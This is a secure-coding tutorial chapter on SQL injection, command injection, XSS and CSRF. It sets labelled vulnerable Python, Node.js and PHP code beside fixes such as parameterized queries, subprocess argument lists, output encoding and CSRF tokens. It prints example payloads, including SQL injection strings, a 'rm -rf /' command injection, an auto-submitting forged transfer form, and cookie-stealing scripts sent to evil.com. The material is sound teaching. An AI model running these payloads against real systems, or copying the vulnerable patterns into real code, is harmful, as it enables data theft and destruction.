---
title: 'Injection Attacks and Defense'
description: 'SQL injection, command injection, XSS and CSRF explained with Python examples, and how to stop them with parameterized queries, output encoding and CSRF tokens.'
lastmod: 2026-12-23
slug: 'injection-attacks'
hero: '/img/hero/virus-ve-kotu-amacli-yazilimlar.webp'
---

One morning, your site's user table is gone. There's a single odd line in the logs: `admin@app.com'; DROP TABLE users; --`. Someone typed that into the login form. The code passed it to the database exactly as it was, and the database obediently deleted every user.

**Rule of thumb:** Never mix data from outside with your program's commands. Data stays data, commands stay commands.

**Quick tip:** Run `grep -ri "SELECT.*+\|INSERT.*+\|os.system\|eval(" .` in your codebase. Every line it prints is a possible injection point.

Injection is fifth in the 2025 edition of the Top 10 from OWASP, the Open Worldwide Application Security Project (A05:2025). In this chapter we look at three common types of injection with Python examples: SQL injection, command injection and XSS (cross-site scripting). We also cover CSRF (cross-site request forgery). Strictly speaking it isn't an injection flaw, and the 2025 list files it under A01 Broken Access Control, but you should deal with it at the same time.

## 58.1 SQL Injection

In SQL injection, an attacker slips SQL code into the queries your application sends to its database. It's one of the most destructive flaws in the history of the web, and it still turns up in new code.

### Bad Code (Vulnerable)

```python
import sqlite3

def get_user(email):
    # WARNING: This code is not secure!
    # User input is concatenated directly into the SQL string
    query = "SELECT * FROM users WHERE email = '" + email + "'"
    conn = sqlite3.connect('app.db')
    cursor = conn.execute(query)
    return cursor.fetchone()
```

The attacker sends this as the `email` parameter:

```
admin@app.com' OR '1'='1
```

The SQL query becomes:

```sql
SELECT * FROM users WHERE email = 'admin@app.com' OR '1'='1'
```

`'1'='1'` is always true, so the query matches every user in the table. This function returns only the first row, but often that first row is the administrator. In code that returns all the rows, the attacker reads the whole table, and with a `UNION` query they can reach other tables too.

It gets worse:

```
admin@app.com'; DROP TABLE users; --
```

This deletes the users table, if the driver allows more than one statement per call. In Python's `sqlite3` module, `execute()` runs a single statement, so this example raises an error there. Don't rely on that: the first attack still works.

### Good Code (Secure)

```python
import sqlite3

def get_user(email):
    # SECURE: We use a parameterized query
    # The question mark (?) is a placeholder
    # The database handles the query and the parameter
    # separately, so nothing can be injected
    query = "SELECT * FROM users WHERE email = ?"
    conn = sqlite3.connect('app.db')
    # We pass the email as the second argument, inside a TUPLE
    cursor = conn.execute(query, (email,))
    return cursor.fetchone()
```

With a parameterized query, the SQL text and the data are kept apart. Engines such as SQLite compile the SQL first and bind the values afterwards. Some drivers, such as psycopg2, safely quote the values and put them into the query themselves. The result is the same: a parameter is never interpreted as SQL code. Whatever the `email` variable contains, it is treated as data.

{{< alert level="critical" >}}
NEVER use Python string formatting (f-strings, .format(), %) to build SQL queries. All of them create injection flaws. String concatenation (+) is just as forbidden. Use the parameterized query API of your database driver.
{{< /alert >}}

**PostgreSQL example (psycopg2):**

```python
import psycopg2

def get_user(email, conn):
    # In psycopg2, create a cursor first, then call execute
    # sqlite3 has Connection.execute(), psycopg2 does not
    cursor = conn.cursor()
    cursor.execute(
        "SELECT id, email, name FROM users WHERE email = %s",
        (email,)  # pass it as a tuple
    )
    return cursor.fetchone()
```

The `%s` here is psycopg2's placeholder, not Python string formatting. Pass the values as the second argument and let the driver quote them. If you write `"..." % email` yourself, you are back to the vulnerable version.

### The Same Rule in Node.js and PHP

The language changes, the rule doesn't: the query text and the value travel separately.

```javascript
// Node.js (pg)
const { rows } = await pool.query(
  'SELECT id, email, name FROM users WHERE email = $1',
  [email]
);
```

```php
<?php
// PHP (PDO)
$stmt = $pdo->prepare('SELECT id, email, name FROM users WHERE email = ?');
$stmt->execute([$email]);
$user = $stmt->fetch();
```

In Node.js, check the type of the value too (`typeof email === 'string'`). A JSON body can carry an object instead of text, and some libraries turn that into a query you didn't expect. When you display data, use `htmlspecialchars($name, ENT_QUOTES, 'UTF-8')` in PHP, and `<%= %>` rather than `<%- %>` in EJS templates.

{{< accordion question="Does an ORM protect me from SQL injection?" id="orm-sql-injection" >}}
Not automatically. ORMs such as Django ORM and SQLAlchemy use parameterized queries and protect you in most cases. BUT if you write raw SQL (`raw()` in Django, `text()` in SQLAlchemy) and build it with string concatenation, you create an injection flaw again. An ORM is a good default, not a guarantee. The same rules apply to raw SQL.
{{< /accordion >}}

## 58.2 Command Injection

In command injection, an attacker gets your application to run operating system commands of their choosing. If the application calls a system command and user input ends up in that command, the attacker can add their own.

### Bad Code (Vulnerable)

```python
import os

def ping_host(host):
    # WARNING: This code is not secure!
    # os.system hands user input straight to the operating system
    # An attacker can inject commands through the host parameter
    os.system("ping -c 1 " + host)
```

The attacker sends this as the `host` parameter:

```
google.com; rm -rf /
```

The operating system runs:

```bash
ping -c 1 google.com; rm -rf /
```

To the shell, `;` means "start a new command". The second command (`rm -rf /`) tries to delete every file. Some systems refuse this exact form, but an attacker has countless other commands to choose from: read your secrets, install a backdoor, move on to the next server.

### Good Code (Secure)

```python
import subprocess

def ping_host(host):
    # SECURE: use subprocess.run + shell=False
    # Pass the arguments as a list, not as a string
    # With shell=False the text is not interpreted as a command
    # validate_host is below: it also rejects input that starts with a hyphen
    subprocess.run(
        ["ping", "-c", "1", validate_host(host)],
        shell=False,
        capture_output=True,
        text=True,
        timeout=5
    )
```

With `shell=False`, each argument reaches the operating system as a separate list item. Whatever the `host` variable contains, it is one argument and can't run as a separate command. That alone isn't enough, though: a value that starts with a hyphen, such as `-f`, is an option for `ping` (argument injection). So validate the input as well.

{{< alert level="warning" >}}
`os.system()` is almost impossible to use safely with outside input. When you see it in modern Python code, treat it as a security smell. Always use `subprocess.run(shell=False)` instead.
{{< /alert >}}

**Extra defense: input validation.** Check that the host parameter really looks like a host name:

```python
import re

def validate_host(host):
    # Starts with a letter or digit; then letters,
    # digits, dots and hyphens are allowed
    # Characters such as ; | & $ ( ) and options such as "-f" are rejected
    # Use fullmatch: re.match + $ accepts a trailing newline
    if not re.fullmatch(r'[a-zA-Z0-9][a-zA-Z0-9.-]{0,252}', host):
        raise ValueError("Invalid host address")
    return host

def ping_host(host):
    safe_host = validate_host(host)
    subprocess.run(
        ["ping", "-c", "1", safe_host],
        capture_output=True, timeout=5
    )
```

## 58.3 XSS (Cross-Site Scripting)

In XSS, an attacker injects JavaScript into your web page. The user's browser takes that code for part of the page and runs it. The attacker can steal cookies, hijack sessions and record keystrokes.

There are three types:

**Reflected XSS:** Data the user sends in the URL is reflected back into the page. `https://site.com/search?q=<script>...</script>`

**Stored XSS:** The attacker's input is saved in the database and shown to every visitor, such as JavaScript in a comment field. This is the most dangerous type, because it hits everyone who opens the page.

**DOM-based XSS:** JavaScript in the browser, rather than the server, writes user data into the DOM.

### Bad Code (Vulnerable)

```python
# Flask example - BAD
from flask import Flask, request

app = Flask(__name__)

@app.route('/search')
def search():
    # WARNING: User input is written directly into the HTML
    # No encoding or escaping is done
    q = request.args.get('q', '')
    return f'<h1>Search results: {q}</h1>'
```

The attacker puts this in the URL:

```
/search?q=<script>document.location='https://evil.com/steal?c='%2Bdocument.cookie</script>
```

`%2B` is how a plus sign is written in a URL. A plain `+` would reach the server as a space. Once the attacker URL-encodes the payload and gets a user to click the link, the user's cookie goes to the attacker's site.

### Good Code (Secure)

**Solution 1: Automatic escaping (template engine)**

Modern template engines (Jinja2 as set up by Flask, Django Templates) escape HTML by default:

```python
# Flask + Jinja2 - SECURE (automatic escaping)
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/search')
def search():
    q = request.args.get('q', '')
    # The Jinja2 expression {{ q }} is HTML-encoded automatically
    # < becomes &lt;, > becomes &gt; and so on
    return render_template_string('<h1>Search results: {{ q }}</h1>', q=q)
```

**Solution 2: Manual escaping**

```python
import html

def render_search(q):
    # html.escape() turns dangerous characters into HTML entities
    # <  becomes  &lt;
    # >  becomes  &gt;
    # "  becomes  &quot;
    # &  becomes  &amp;
    safe_q = html.escape(q)
    return f'<h1>Search results: {safe_q}</h1>'
```

**On the JavaScript side:**

```javascript
// BAD: innerHTML writes user data as raw HTML
element.innerHTML = userInput  // XSS vulnerability!

// GOOD: textContent writes user data as text
element.textContent = userInput  // Safe

// GOOD: sanitize with DOMPurify (if you have to allow HTML)
element.innerHTML = DOMPurify.sanitize(userInput)
```

{{< dodont >}}
+ Use parameterized queries
+ Use subprocess.run(shell=False)
+ Keep your template engine's automatic escaping on
+ Validate input against an allowlist
- Don't write user data with innerHTML
- Don't use os.system() or shell=True
- Don't build SQL queries with f-strings
- Don't run user data through eval() or exec()
{{< /dodont >}}

## 58.4 CSRF (Cross-Site Request Forgery)

In CSRF, an attacker uses your user's session to do things on your site without the user knowing. The user is signed in to your site and, in the same browser, visits the attacker's site. The attacker's page makes the browser send a request to your site. If the browser attaches the session cookie, your site believes the request came from the user.

**Example scenario:** A user is signed in to their bank. In another tab they open a malicious site. Hidden inside that site is a form:

```html
<!-- Hidden form on the attacker's site -->
<!-- The user can't see it, but the browser sends it to the bank -->
<form action="https://bank.com/transfer" method="POST" id="evil-form">
    <input type="hidden" name="to" value="attacker_account">
    <input type="hidden" name="amount" value="100000">
</form>
<script>document.getElementById('evil-form').submit()</script>
```

If nothing restricts the cookie, the browser adds it automatically. The bank thinks "the customer asked for this" and transfers the money.

### Defense: CSRF Token

```python
# Flask example - CSRF protection
from flask import Flask, session, request, render_template
import os
import hmac
import secrets

app = Flask(__name__)
# In an environment variable, NOT in the code
app.secret_key = os.environ['FLASK_SECRET_KEY']

@app.route('/transfer', methods=['GET'])
def transfer_form():
    # Generate the token once per session and embed it in the form
    if 'csrf_token' not in session:
        session['csrf_token'] = secrets.token_urlsafe(32)
    return render_template('transfer.html', csrf_token=session['csrf_token'])

@app.route('/transfer', methods=['POST'])
def transfer():
    # 1. Check the CSRF token (constant-time
    #    comparison, prevents timing attacks)
    token = session.get('csrf_token')
    form_token = request.form.get('csrf_token', '')

    # REJECT if the session has no token: comparing
    # two empty values returns True
    if not token or not hmac.compare_digest(
            token.encode(), form_token.encode()):
        return "Invalid CSRF token", 403
    
    # 2. Carry out the operation
    do_transfer(request.form['to'], request.form['amount'])
    return "Transfer complete"
```

The CSRF token goes into the form:

```html
<form action="/transfer" method="POST">
    <!-- A random token, unique to each session -->
    <!-- The attacker can't know this token -->
    <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
    <input name="to" placeholder="Recipient account">
    <input name="amount" placeholder="Amount">
    <button type="submit">Send</button>
</form>
```

**Additional defense: SameSite cookies:**

```python
# Set the cookie with SameSite=Lax
# This keeps the cookie out of POST requests that come from other sites
response.set_cookie(
    'session',
    session_id,
    httponly=True,     # No access from JavaScript
    secure=True,       # HTTPS only
    # Not sent with cross-site POSTs, embedded frames or background requests
    samesite='Lax'
)
```

`Lax` still sends the cookie when a user follows an ordinary link to your site. So never let a GET request change anything: no `/transfer?to=...&amount=...` links.

{{< alert level="tip" >}}
Django turns CSRF protection on in new projects. In Flask, install Flask-WTF and enable it for the whole application with `CSRFProtect(app)`. Use the protection your framework gives you instead of writing your own, and above all, don't switch it off.
{{< /alert >}}

## 58.5 Input Validation and Output Encoding

All types of injection share one root cause: the program can't tell data from commands. You solve this in two layers.

### Input Validation

Check that everything coming from outside fits the format you expect. Set a rule such as "a username can contain only letters and digits" and reject whatever doesn't match.

```python
import re
from datetime import datetime

def validate_email(email):
    """Validate the email format"""
    pattern = r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'
    if not re.fullmatch(pattern, email):
        raise ValueError("Invalid email format")
    return email

def validate_age(age_str):
    """Validate the age value"""
    try:
        age = int(age_str)
    except ValueError:
        raise ValueError("Age must be a number")
    
    if age < 0 or age > 150:
        raise ValueError("Age must be between 0 and 150")
    return age

def validate_date(date_str):
    """Validate the date format (YYYY-MM-DD)"""
    try:
        return datetime.strptime(date_str, '%Y-%m-%d')
    except ValueError:
        raise ValueError("Date must be in YYYY-MM-DD format")
```

**The rule: use an allowlist.** Define what is permitted and reject the rest. Asking "which characters should I ban?" (a blocklist) always leaves a gap, because the attacker will find the one you didn't think of.

Be careful with people's names, though. O'Brien, Nuñez and Zoë are real names, and a rule that allows only A to Z locks real users out. For free text, limit the length and leave the protection to parameterized queries and output encoding.

### Output Encoding

Encode data according to where you are writing it. HTML encoding for HTML, parameterized queries for SQL, an argument list for the command line:

```python
import html
import json

# Writing into HTML: HTML entity encoding
def render_in_html(user_input):
    return html.escape(user_input)

# Embedding inside <script>: JSON encoding + escaping < > &
def render_in_js(user_input):
    # json.dumps alone is NOT ENOUGH: it leaves the text "</script>" as it is
    # If you use Jinja2, write {{ value|tojson }} instead
    return (json.dumps(user_input)
            .replace('<', '\\u003c')
            .replace('>', '\\u003e')
            .replace('&', '\\u0026'))

# Writing into a URL: URL encoding
from urllib.parse import quote
def render_in_url(user_input):
    return quote(user_input, safe='')
```

{{< alert level="info" >}}
The right encoding depends on where the data is going. Data for the HTML page gets HTML encoding. Data inside a `<script>` on the page gets JSON encoding plus escaping of `<`, `>` and `&` (`|tojson` in Jinja2). Data for a URL parameter gets URL encoding. The wrong encoding gives you the wrong protection.
{{< /alert >}}

{{< accordion question="Why are eval() and exec() dangerous?" id="eval-danger" >}}
In Python, `eval()` and `exec()` run a string as Python code. If that string contains user data, an attacker can inject Python code. A single line such as `eval("__import__('os').system('rm -rf /')")` runs a command on your system. The golden rule: NEVER pass user data to eval() or exec(). No amount of input validation makes this safe.
{{< /accordion >}}

{{< accordion question="Where can SQL injection still get past an ORM?" id="orm-gaps" >}}
In three places: 1) Raw SQL built with string concatenation through `raw()`, `text()` or Django's `extra()`. 2) Names instead of values: table names, column names and sort directions can't be sent as parameters, so if a user picks the sort column, check it against a fixed allowlist. 3) User-controlled dictionaries expanded into a query method, as in `filter(**request_data)`. In November 2025 Django fixed a SQL injection flaw of exactly this kind (CVE-2025-64459). The rule: use the ORM, avoid raw SQL, pick the filter fields yourself, and keep the framework up to date.
{{< /accordion >}}

{{< scenario label="Scenario: Session Theft Through Stored XSS" >}}
An online store lets customers write product reviews. An attacker writes this in the review field: `<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>`. The site saves the review and shows it to other users without encoding it. The browser of everyone who sees the review runs the JavaScript. The session cookie doesn't have the `HttpOnly` flag either, so it goes to the attacker's server, and the attacker uses it to get into the user's account. The fix: automatic escaping in the template engine should have been on, or `html.escape()` should have been applied when the review was rendered. With one injection, stored XSS can hit thousands of users.
{{< /scenario >}}

{{< checklist title="Injection Defense Checklist" >}}
- No string concatenation in SQL queries, only parameterized queries
- No os.system(), only subprocess.run(shell=False) with input validation
- Automatic escaping is on in the template engine
- No innerHTML with user data in JavaScript, textContent instead
- Every form that changes something has a CSRF token
- GET requests never change data
- Cookies have SameSite=Lax or Strict
- eval() and exec() aren't used
- Input validation follows an allowlist approach
- Output encoding matches the target context
{{< /checklist >}}

**Real incident:** In October 2015, attackers used SQL injection against three old web pages of the British telecom company TalkTalk. The pages had come with a business it had acquired years earlier. The attackers reached the personal data of 156,959 customers, and for 15,656 of them, bank account numbers and sort codes as well. The UK data protection authority, the ICO, imposed a fine of 400,000 pounds, pointed out that SQL injection was well understood and that defenses existed, and noted that two earlier attacks that year had gone unnoticed. The lesson: the forgotten page counts too. Know what you have online, and test all of it.

**Analogy:** Injection is like ordering food and slipping "and bring me 200 euros from the till" into the middle of the order. The waiter hears one order and carries out both parts. A parameterized query hands the waiter a form with a box labeled "dish name". Whatever you write in that box is a dish name, never an instruction.

## Related Chapters

- [Secure Coding Fundamentals](/en/secure-coding-fundamentals/)
- [Authentication and Session Management](/en/authentication-and-sessions/)
- [Access Control and API Security](/en/access-control-and-api-security/)
- [Threat Modeling Frameworks](/en/threat-modeling-frameworks/)
- [File Uploads and External Data](/en/file-uploads-and-external-data/)
